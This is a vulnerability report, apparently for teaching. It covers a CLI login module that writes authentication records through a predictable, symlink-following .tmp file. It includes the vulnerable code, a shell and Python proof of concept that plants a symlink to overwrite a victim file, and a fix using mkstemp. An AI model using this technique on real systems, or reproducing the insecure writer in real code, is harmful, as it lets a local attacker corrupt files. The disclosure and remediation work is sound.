# Symlink-Following Temporary File Writer Allows Arbitrary File Overwrite in CLI Authentication Records

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-008 |
| **Category** | Source Code Review |
| **Severity** | Medium |
| **CVSS v3.1** | 4.4 (`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:L`) |
| **CWE** | CWE-59: Improper Link Resolution Before File Access ('Link Following') (also CWE-377: Insecure Temporary File) |
| **OWASP** | Not applicable. |
| **Affected Component** | Authentication-record writer in a command-line tool's login module |
| **Status** | Reported |

---

## 1. Executive Summary

The login module of a command-line tool saves a small account-metadata file by writing to a predictable temporary neighbour and then renaming it into place. The temporary name is derived from public account identifiers, and the write follows symbolic links. A local attacker who can create a symlink with that name can make the tool overwrite a file of the attacker's choosing with the serialized record, using the victim's privileges, during a normal login.

## 2. Vulnerability Description

When a user signs in through a device-code flow, the tool stores non-secret account metadata (authority, client identifier, home account identifier, and username) in a JSON record so it can locate the encrypted token cache later. The record path is deterministic and lives under a per-user state directory.

To write the record "atomically", the code derives a sibling temporary path with a `.tmp` suffix, writes the serialized record to it, applies restrictive permissions, and renames the temporary file onto the real record path. The writer used for the temporary file follows symbolic links, and the temporary name is predictable from the account identifiers shown to the user.

If an attacker pre-plants a symbolic link at the temporary path, the record is written to the link target. The subsequent rename then places the link itself at the record path, so the real record file is replaced by a symlink to the attacker's chosen file. In addition, restrictive permissions are applied only after the write, so the temporary file is briefly created with the process umask.

## 3. Affected Component

- Application / module: Command-line login and authentication-record persistence module
- Endpoint or file: `src/cli/auth.py` (placeholder path), functions `auth_record_path()` and `save_auth_record()`
- Version: `Not disclosed`

## 4. Root Cause Analysis

```python
def save_auth_record(*, authentication_record: Any, path: Path) -> None:
    temporary_path = path.with_suffix(".tmp")
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        temporary_path.write_text(authentication_record.serialize(), encoding="utf-8")
        temporary_path.chmod(0o600)
        temporary_path.replace(path)
    except (OSError, ValueError) as exc:
        raise CliAuthError(...) from exc
```

- `path.with_suffix(".tmp")` produces a deterministic sibling name. The record name itself is derived from a hash of the tenant and client identifiers, so an attacker who can read the login configuration can compute the temporary path in advance.
- `temporary_path.write_text(...)` opens the existing path and follows a symbolic link if one is present, so the payload goes to the link target rather than to a fresh file.
- `chmod(0o600)` runs only after the write; the file is created earlier with whatever permissions the process umask allows.
- `replace(path)` renames the temporary entry onto the record path. Because the temporary entry is the symlink, the record path becomes a symlink to the target.

The same writer is reached from the device-code authentication provider after a successful login, and from any other code path that persists a record.

## 5. Prerequisites and Attack Scenario

- **Access required:** The attacker can create files or symlinks inside the victim's per-user authentication state directory (for example, a co-resident local account or another process running as that user).
- **Knowledge required:** The victim's tenant and client identifiers, which are available from the tool's login configuration.
- **Conditions:** The victim completes a device-code login, or any operation that invokes the record writer.

An attacker computes the record filename from the tenant/client pair, creates a symlink at the corresponding `.tmp` path pointing at a file the victim trusts (such as a configuration or state file), and waits. When the victim logs in, the tool writes the JSON record through the symlink and renames the symlink onto the record path. The attacker's target file now contains the record, and the record path itself is a link the attacker controls. Because the tool later loads account metadata from that path, a planted record can also influence which home account identifier and authority are used to locate the encrypted token cache.

## 6. Steps to Reproduce

These steps follow the method used in the original report: the installed writer was invoked directly with a real identity-record object rather than driving a complete online login.

1. Set up a Python environment with the tool's source tree and its identity-library dependency installed.
2. Obtain the record path from the real path helper using a sample tenant/client configuration. Confirm that the filename is a deterministic hash of those identifiers plus a `.json` suffix.
3. As the attacker, remove any existing record and `.tmp` file, create a victim file containing known marker text, and create a symlink at the predictable `.tmp` path pointing to the victim file.
4. Invoke the real record-writing function with an identity-record object and the computed record path, as the login flow would after a successful device-code prompt.
5. Confirm that the victim file now contains the serialized record JSON.
6. Inspect the record path and confirm it is now a symlink to the victim file.
7. Optionally point the symlink at a configuration or state file the victim later trusts to demonstrate the integrity impact.

The complete device-code login could not be exercised offline because it requires a live identity tenant and an interactive user login. Verification therefore called the installed writer directly with a real identity-record object; no write logic was reimplemented.

## 7. Proof of Concept

```bash
# 1. Compute the deterministic record path via the real helper.
python - <<'PY'
from tool.cli.auth import auth_record_path, AuthConfig
cfg = AuthConfig(client_id="<CLIENT_ID>", tenant_id="<TENANT_ID>", enabled=True)
print(auth_record_path(auth_config=cfg))
PY
# Example output:
# /home/<user>/.toolstate/auth_cache/auth-record-<hash>.json

# 2. Plant the symlink at the predictable temporary neighbour.
export REC="$HOME/.toolstate/auth_cache/auth-record-<hash>.json"
mkdir -p "$(dirname "$REC")"
echo "ORIGINAL CONTENT" > "$HOME/victim-file.json"
rm -f "$REC" "$REC.tmp"
ln -s "$HOME/victim-file.json" "${REC%.json}.tmp"
```

```python
# 3. Invoke the real writer exactly as the login flow does.
from pathlib import Path
from tool.cli.auth import save_auth_record

save_auth_record(
    authentication_record=identity_record,
    path=Path.home() / ".toolstate" / "auth_cache" / "auth-record-<hash>.json",
)
print("saved")
```

Observed result:

```text
saved

$ cat "$HOME/victim-file.json"
{"authority": "https://idp.example.com/<TENANT_ID>", "clientId": "<CLIENT_ID>",
 "homeAccountId": "<REDACTED_ACCOUNT>", "tenantId": "<TENANT_ID>",
 "username": "<REDACTED_ACCOUNT>", "version": "<SCHEMA_VERSION>"}

$ readlink "$REC"
/home/<user>/victim-file.json
```

A control run without the planted symlink writes the record normally and leaves the victim file unchanged.

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Called the real path helper with a sample tenant/client configuration | It returned a deterministic record filename derived from the identifiers |
| E-02 | Created a symlink at the predictable `.tmp` path pointing to a victim file | The symlink was created successfully |
| E-03 | Invoked the installed record-writing function | It reported success and wrote the serialized record |
| E-04 | Read the attacker-chosen victim file | It contained the serialized authentication-record JSON |
| E-05 | Inspected the record path with `readlink` | The record path was a symlink to the victim file |
| E-06 | Repeated the flow without a planted symlink | No overwrite occurred; the record was written normally |

## 9. Impact

- **Confidentiality:** None directly. The record contains non-secret account metadata and no access token; the encrypted token cache is stored separately through the platform credential store.
- **Integrity:** Low. An arbitrary file chosen by the attacker is overwritten with a fixed-format JSON record. The record path can also be left as an attacker-controlled symlink, allowing the loaded account metadata to be manipulated.
- **Availability:** Low. The overwritten file's previous content is destroyed.
- **Business impact:** A local attacker can corrupt a file the victim trusts and alter the metadata used to locate the encrypted token cache. No direct credential disclosure was demonstrated.

## 10. Severity Justification

The original report assigns **4.4 (Medium)** with the vector `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:L`.

- `AV:L` — the attacker must create a file or link in the victim's local state directory.
- `AC:L` — the temporary name is deterministic and the write follows links without special timing.
- `PR:L` — any local user or process that can write to the state directory qualifies.
- `UI:N` — a normal login by the victim is sufficient; no attacker-triggered interaction is needed.
- `S:U` — effects stay on the local host.
- `C:N` — the record is written to the attacker's file, not read from it, and contains no token.
- `I:L` — an arbitrary file is overwritten with a serialized record.
- `A:L` — the overwritten file's previous content is lost.

The score and vector are consistent with the demonstrated overwrite and are retained.

## 11. Remediation

1. **Immediate fix:** Create the temporary file with an exclusive, unpredictable name using `tempfile.mkstemp`, apply `fchmod` before writing, write through the returned descriptor, and rename with `os.replace`.
2. **Long-term fix:** Add a regression test that plants a symlink at any predictable sibling path and asserts that the target is not modified. Apply the same fix to every writer that shares this pattern.
3. **Defense in depth:** Reject or repair symlinks at the record path before and after the write, and verify that the record directory is owned by the victim and not group- or world-writable.

```diff
- temporary_path = path.with_suffix(".tmp")
- temporary_path.write_text(authentication_record.serialize(), encoding="utf-8")
- temporary_path.chmod(0o600)
- temporary_path.replace(path)
+ import os
+ import tempfile
+
+ fd, temporary_path = tempfile.mkstemp(
+     dir=path.parent, prefix=f".{path.name}.", suffix=".tmp"
+ )
+ os.fchmod(fd, 0o600)
+ with os.fdopen(fd, "w", encoding="utf-8") as handle:
+     handle.write(authentication_record.serialize())
+ os.replace(temporary_path, path)
```

## 12. Key Takeaways for Learners

- **Deterministic temporary names are a vulnerability, not a convenience.** A predictable sibling path lets a local attacker pre-position a link.
- **"Atomic rename" does not imply safe creation.** Security depends on how the temporary file is opened, not only on the final rename.
- **Apply permissions at creation time.** A `chmod` after the write leaves a window with umask-based permissions.
- **Follow the data through the loader.** The overwrite matters because the same path is later read as trusted account metadata.
- **State the verification limits.** Calling the installed writer directly is honest and sufficient when the full online flow is unavailable, provided the report says so.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-59: Improper Link Resolution Before File Access ('Link Following') — https://cwe.mitre.org/data/definitions/59.html
- CWE-377: Insecure Temporary File — https://cwe.mitre.org/data/definitions/377.html
- Python documentation: `tempfile.mkstemp` — https://docs.python.org/3/library/tempfile.html#tempfile.mkstemp
- OWASP: Insecure Temporary File — https://owasp.org/www-community/vulnerabilities/Insecure_Temporary_File
